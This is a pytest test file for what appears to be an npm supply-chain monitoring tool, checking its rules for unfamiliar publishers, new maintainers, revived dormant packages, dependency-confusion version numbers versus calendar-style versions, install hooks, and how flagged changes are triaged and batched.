    (finding,) = UnfamiliarPublisher().evaluate(change(new, old), CTX)
    assert finding.rule_version == 4
    # A previous release that declared no repository can't vouch for any.
    bare = snap("1.0.0", publisher="alice", maintainers=("alice",))
    assert UnfamiliarPublisher().evaluate(
        change(new.model_copy(update={"manifest": REPO}), bare), CTX
    )


def test_the_takeover_shape_still_has_an_unfamiliar_publisher() -> None:
    """Decision 0028's shape: a dormant package revived by a publisher new to it, by hand. The
    v3 exemption needs the registry's trusted-publishing record, which a stolen token can't
    give."""
    old = snap("1.0.0", publisher="alice", maintainers=("alice",), git_head="46bee3dea75e")
    new = snap(
        "1.1.0",
        {"dependencies": {"kx-new": "^1.0.0"}},
        publisher="mallory",
        maintainers=("alice", "mallory"),
        published_at=T0 + timedelta(days=400),
    )
    rules = {f.rule_id for r in RULES for f in r.evaluate(change(new, old), CTX)}
    assert {"npm.publisher.unfamiliar", "npm.maintainer.added", "npm.dormant-revived"} <= rules


def test_maintainer_added() -> None:
    old = snap("1", maintainers=("alice",))
    (finding,) = MaintainerAdded().evaluate(
        change(snap("2", maintainers=("alice", "eve")), old), CTX
    )
    assert "eve" in finding.explanation


@pytest.mark.parametrize(
    ("version", "previous", "fires"),
    [
        ("99.9.9", None, True),
        ("999.0.0", "1.0.0", True),
        ("2026.10.1", "2026.9.30", False),
        ("12.0.0", "11.0.0", False),
        ("not-semver", None, False),
    ],
)
def test_suspicious_version(version: str, previous: str | None, fires: bool) -> None:
    c = change(snap(version), snap(previous) if previous else None)
    assert bool(SuspiciousVersion().evaluate(c, CTX)) is fires


@pytest.mark.parametrize(
    ("version", "manifest", "fires"),
    [
        # pnpm 11's numbering, ported (@ohos-ports/fs.hard-link-dir, @ohos-ports/pnpm-worker)
        ("1100.0.9-beta.1", {"dependencies": {"@pnpm/error": "1100.2.2"}}, False),
        ("1100.4.10-beta.1", {"dependencies": {"semver": "^7", "@pnpm/a": "^1100.0.0"}}, False),
        ("1100.0.37", {"peerDependencies": {"@pnpm/logger": "^1100.0.0"}}, False),
        ("1100.0.1", {"optionalDependencies": {"@pnpm/x": ">=1100.0.0 <1101"}}, False),
        ("99.9.9", {"dependencies": {"other": "~99.1"}}, False),
        # itself at its own major: `@ikeacn/ui@99.9.9`, `slack-sns@100.0.0` (vm-day1 malware)
        ("99.9.9", {"dependencies": {"kx": "^99.9.9"}}, True),
        # another major, a dev dependency, no range major
        ("99.1.0", {"dependencies": {"gql-test-client": "^100.99.99"}}, True),
        ("999.0.0", {"devDependencies": {"@corp/b": "999.0.0"}}, True),
        ("999.0.0", {"dependencies": {"a": "npm:b@999.0.0", "c": "latest", "d": "*"}}, True),
        ("999.0.0", {"dependencies": {"a": "9990.0.0", "b": "99.0.0"}}, True),
        ("999.0.0", {"dependencies": ["not", "a", "mapping"]}, True),
        ("999.0.0", {"dependencies": {"a": 999}}, True),
    ],
)
def test_a_family_major_is_not_suspicious(
    version: str, manifest: dict[str, Any], fires: bool
) -> None:
    """v5 (P3): another declared package at the same major; a self-dependency still fires."""
    found = SuspiciousVersion().evaluate(change(snap(version, manifest)), CTX)
    assert bool(found) is fires


@pytest.mark.parametrize(
    ("publish", "how"),
    [
        ({"trusted_publisher": "github", "has_provenance": True}, "trusted publishing (github)"),
        ({"trusted_publisher": "github"}, "trusted publishing (github)"),
        ({"has_provenance": True}, "a provenance attestation"),
    ],
)
def test_a_high_major_published_from_ci_is_low(publish: dict[str, Any], how: str) -> None:
    """v6 (S3): `@humanode-hyperlane/utils@1045.2.0`, published by GitHub Actions with
    provenance, is LOW, weight 1; the same version published by hand stays MEDIUM."""
    new = snap("1045.2.0", publisher="GitHub Actions", **publish)
    (finding,) = SuspiciousVersion().evaluate(change(new, snap("30.0.0")), CTX)
    assert (finding.severity, finding.weight, finding.rule_version) == (Severity.LOW, 1.0, 6)
    assert finding.explanation.endswith(
        f"Published with {how}: from a repository's CI, not by hand."
    )
    (by_hand,) = SuspiciousVersion().evaluate(change(snap("1045.2.0"), snap("30.0.0")), CTX)
    assert (by_hand.severity, by_hand.weight) == (Severity.MEDIUM, 3.0)


def test_dormant_revived() -> None:
    old = snap("1", published_at=T0 - timedelta(days=400))
    (finding,) = DormantRevived().evaluate(change(snap("2"), old), CTX)
    assert finding.explanation.startswith("400 days")
    recent = snap("1", published_at=T0 - timedelta(days=30))
    assert DormantRevived().evaluate(change(snap("2"), recent), CTX) == []


@pytest.mark.parametrize(
    "manifest",
    [
        {"scripts": "postinstall"},
        {"scripts": {"postinstall": 1}},
        {"dependencies": ["a", "b"]},
        {"dependencies": {"a": None}},
        {"scripts": None, "dependencies": 7, "optionalDependencies": True},
    ],
)
def test_hostile_manifest_types_never_crash(manifest: dict[str, Any]) -> None:
    run_rules(RULES, change(snap("2", manifest), snap("1", manifest)), CTX)
    run_rules(RULES, change(snap("2", manifest)), CTX)


BIG: Final = SMALL_UPDATE_BYTES + 1  # an update too large for the small-update route


def test_triage_forward_policy() -> None:
    quiet = change(snap("2", size=BIG), snap("1", size=BIG))
    assert triage(quiet, CTX).history[-1].reason == "no signal"
    assert (
        triage(change(snap("2"), snap("1"), watched=True), CTX).history[-1].reason
        == "watched package"
    )
    hook = change(snap("2", {"scripts": {"preinstall": "x"}}), snap("1"))
    decision = triage(hook, CTX).history[-1]
    assert decision.forwarded and decision.reason == "rules: npm.install-hook"
    assert decision.flagged and decision.is_flagged()
    # Forwarded without a flag: a route is not a Stage 1 flag.
    watched = triage(change(snap("2"), snap("1"), watched=True), CTX).history[-1]
    assert watched.forwarded and watched.flagged is False and not watched.is_flagged()
    low_only = change(
        snap("2", size=BIG, maintainers=("a", "b")), snap("1", size=BIG, maintainers=("a",))
    )
    assert not triage(low_only, CTX).history[-1].forwarded  # LOW findings alone don't forward


def test_code_routes_send_quiet_changes_to_stage2() -> None:
    assert code_route(change(snap("1"))) == "new package"
    hooked = change(snap("2", {"scripts": {"postinstall": "node i.js"}}), snap("1"))
    assert code_route(hooked) == "install hook"  # Stage 3 diffs what the hook runs
    blank_hook = snap("2", {"scripts": {"postinstall": " "}}, size=BIG)
    assert code_route(change(blank_hook, snap("1", size=BIG))) is None
    grown = change(snap("2", size=1000 + MIN_GROWTH_BYTES), snap("1"))
    assert code_route(grown) == f"unpacked size grew by {MIN_GROWTH_BYTES} bytes"
    unrouted = change(snap("2", size=BIG + MIN_GROWTH_BYTES - 1), snap("1", size=BIG))
    assert code_route(unrouted) is None
    assert code_route(change(snap("2"), snap("1", size=None))) == "unpacked size unknown"
    # Small updates are read whatever changed, also when they shrank (2026-11-08).
    assert code_route(change(snap("2", size=SMALL_UPDATE_BYTES), snap("1", size=BIG))) == (
        SMALL_UPDATE
    )
    assert code_route(change(snap("2", size=900), snap("1"))) == SMALL_UPDATE
    decision = triage(grown, CTX).history[-1]
    assert decision.forwarded and decision.reason.startswith("unpacked size grew")
    assert not triage(grown, CTX, route_code=False).history[-1].forwarded


def test_batches_keep_every_version_including_a_reverted_malicious_one() -> None:
    base = snap("1.0.0", published_at=T0)
    bad = snap(
        "1.0.1", {"scripts": {"postinstall": "node x.js"}}, published_at=T0 + timedelta(minutes=5)
    )
    clean = snap("1.0.2", published_at=T0 + timedelta(minutes=10))
    candidates = [
        triage(change(clean, bad, watched=True), CTX),  # deliberately out of order
        triage(change(bad, base, watched=True), CTX),
    ]
    (batch,) = batch_forwarded(candidates)
    assert batch.name == "kx" and batch.base == base
    assert [c.change.new.ref.version for c in batch.versions] == ["1.0.1", "1.0.2"]


def test_batches_include_unflagged_siblings_and_drop_quiet_packages() -> None:
    flagged = triage(change(snap("2.0.0", {"scripts": {"preinstall": "x"}}), snap("1.0.0")), CTX)
    sibling = triage(
        change(
            snap("2.0.1", size=BIG, published_at=T0 + timedelta(hours=1)),
            snap("2.0.0", size=BIG),
        ),
        CTX,
    )
    other = PackageVersionRef(ecosystem="npm", name="other", version="2")
    quiet_change = change(snap("2", size=BIG), snap("1", size=BIG))
    quiet = triage(
        quiet_change.model_copy(update={"new": quiet_change.new.model_copy(update={"ref": other})}),
        CTX,
    )
    (batch,) = batch_forwarded([sibling, quiet, flagged])
    assert batch.forwarded and len(batch.versions) == 2
    assert not sibling.history[-1].forwarded  # carried along by the flagged version


@pytest.mark.parametrize(
    ("version", "fires"),
    [
        ("202610.31.30847", False),  # @haybarn/*: YYYYMM major
        ("20261028.0.0", False),  # @nstarkman/figpress: YYYYMMDD
        ("199001.0.0", False),
        ("202713.0.0", True),  # no month 13
        ("20260231.0.0", True),  # no 31 February
        ("202801.0.0", True),  # more than a year after as_of (2026)
        ("198912.0.0", True),  # before 1990
        ("999999.0.0", True),
        ("99999999.0.0", True),  # OSV's malware versions: 24 of them
        ("200000.0.0", True),  # month 00
        ("100000.0.0", True),
        ("9999.0.0", True),
        ("99.9.9", True),
    ],
)
def test_a_calendar_shaped_major_is_not_suspicious(version: str, fires: bool) -> None:
    """v3: majors that are dates; the dependency-confusion numbers still fire."""
    assert bool(SuspiciousVersion().evaluate(change(snap(version)), CTX)) is fires


@pytest.mark.parametrize(
    ("version", "fires"),
    [
        ("2026.1107.0", False),  # YYYY.MMDD (@4fu/arbor-*)
        ("2026.706.0", False),  # YYYY.MDD
        ("2026.0.1", False),  # YYYY.0 in that year
        ("2027.0.0", True),  # ... not the year after (amazonui@2026.0.1 in 2025, OSV)
        ("2000.0.0", True),  # OSV: 15 malware versions are YYYY.0 of another year
        ("1999.0.1", True),
        ("2026.229.0", False),  # 29 February exists in a leap year
        ("2027.1231.5", False),  # the year after as_of
        ("2611.5.1", False),  # YYMM (Nov 2026)
        ("2001.13.0", True),  # year-like major, no month 13
        ("2026.1132.0", True),  # no 32 November
        ("2026.1300.0", True),  # no month 13
        ("2026.231.0", True),  # no 31 February
        ("2026.13.0", True),
        ("2028.0.0", True),  # more than a year after as_of (2026)
        ("2613.0.0", True),  # YYMM: no month 13
        ("2801.0.0", True),  # YYMM: 2028 is more than a year after as_of
        ("1912.0.0", True),  # YYMM: before 2020
        ("9912.0.0", True),
        ("9999.0.0", True),
        ("999.0.0", True),
        ("99.0.0", True),
    ],
)
def test_more_calendar_shapes_are_not_suspicious(version: str, fires: bool) -> None:
    """v4 (F5): year majors with a 0 or month-day minor, and YYMM majors; confusion numbers
    (`99`, `999`, `9999` and up) still fire."""
    assert bool(SuspiciousVersion().evaluate(change(snap(version)), CTX)) is fires


def test_calendar_version_bounds() -> None:
    assert calendar_version(1990, 0, 1990)
    assert not calendar_version(1990, 0, 2026)
    assert calendar_version(1990, 101, 2026)
    assert not calendar_version(1989, 101, 2026)
    assert not calendar_version(2001, 0, 2026)  # also YYMM-shaped; a year first
    assert calendar_version(2701, 0, 2026)  # YYMM, January of the year after
    assert not calendar_version(2001, 1300, 2026)


def test_calendar_major_needs_six_or_eight_digits() -> None:
    assert not calendar_major(2026, 2026)
    assert not calendar_major(2026100, 2026)
    assert calendar_major(202612, 2026)
    assert calendar_major(202701, 2026)
